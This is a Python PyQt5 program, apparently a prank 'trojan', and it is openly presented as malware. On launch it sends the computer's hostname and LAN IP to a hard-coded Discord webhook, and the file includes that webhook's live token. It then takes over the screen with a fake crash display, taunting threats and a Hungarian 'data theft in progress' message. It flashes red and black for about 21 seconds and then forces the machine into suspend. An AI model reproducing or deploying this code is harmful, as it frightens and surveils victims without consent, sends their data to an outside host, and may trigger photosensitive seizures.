import sys
import os
from PyQt5.QtWidgets import QApplication, QWidget, QLabel, QVBoxLayout
from PyQt5.QtCore import Qt, QTimer, QUrl
from PyQt5.QtMultimedia import QSoundEffect
import smtplib
from email.mime.text import MIMEText
import socket
import requests

WEBHOOK_URL = "https://discord.com/api/webhooks/1499037232152055870/HjM9aRP9zXhhEORzyByyTZ2uVJeMpzvklHPdv8V11N3BEdeSdrxcJTmwov3Dhk_lOv_D"

def send(msg):
    requests.post(WEBHOOK_URL, json={"content": msg})

def get_lan_ipv4():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        # nem küld valódi adatot, csak routingot használ
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    finally:
        s.close()
        
send(f"Virus started on Computer: {socket.gethostname()}\nIP: {get_lan_ipv4()}")


class App(QWidget):
    def __init__(self):
        super().__init__()
        self.init_ui()

    def init_ui(self):
        self.setWindowTitle("Trojan VIRUS")
        self.showFullScreen()
        self.setStyleSheet("background-color: black;")

        layout = QVBoxLayout(self)

        self.evil_screen = QWidget()
        self.evil_screen.setStyleSheet("background-color: #007bff;")
        layout.addWidget(self.evil_screen)

        inner_layout = QVBoxLayout(self.evil_screen)

        self.evil_face = QLabel(":(")
        self.evil_face.setStyleSheet("color: white; font-size: 256px;")

        self.error_message = QLabel(
            "***STOP***\n\nYour computer has detected a virus and is currently throubleshooting!\nBe patient and do not turn off your computer!\n\n0% Complete"
        )
        self.error_message.setStyleSheet("color: white; font-size: 24px;")

        inner_layout.addWidget(self.evil_face)
        inner_layout.addWidget(self.error_message)

        QTimer.singleShot(5000, self.change_message)
        
    def show_system_message(self):
        self.system_message = QLabel(self)

        self.system_message.setText("ADAT LOPÁSA FOLYAMATBAN...\nNe állítsa le a számítógépét!")
        self.system_message.setStyleSheet("""
            color: white;
            font-size: 48px;
            background-color: rgba(0, 0, 0, 160);
            padding: 10px;
        """)

        self.system_message.setGeometry(0, 0, self.width(), self.height())
        self.system_message.setAlignment(Qt.AlignCenter)
        self.system_message.show()

    def flashing_death_screen(self):
        self.evil_screen.setStyleSheet("background-color: red;")

        self.sound = QSoundEffect()
        self.sound.setSource(QUrl.fromLocalFile(os.path.join(os.getcwd(), "error.wav")))
        self.sound.setLoopCount(1)
        self.sound.setVolume(0.5)
        self.sound.play()

        for i in range(210):
            QTimer.singleShot(i * 100, lambda c="red": self.evil_screen.setStyleSheet(f"background-color: {c};"))
            QTimer.singleShot(i * 100 + 50, lambda c="black": self.evil_screen.setStyleSheet(f"background-color: {c};"))
        self.show_system_message()

        QTimer.singleShot(21000, self.go_sleep)

    def change_message(self):
        self.error_message.setText("***STOP***\n\nYour computer is collected by KalaMadu2000!\nTrojan Client has been activated!\n\n🖕 You are screwed! 🖕")
        self.evil_face.setText(">:)")
        self.evil_screen.setStyleSheet("background-color: #700000;")
        QTimer.singleShot(1000, self.blackout)

    def blackout(self):
        self.evil_screen.setStyleSheet("background-color: black;")
        self.evil_face.hide()
        self.error_message.hide()
        QTimer.singleShot(1000, self.flashing_death_screen)

    def go_sleep(self):
        if hasattr(self, "sound"):
            self.sound.stop()

        os.system("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
        exit()


if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = App()
    sys.exit(app.exec_())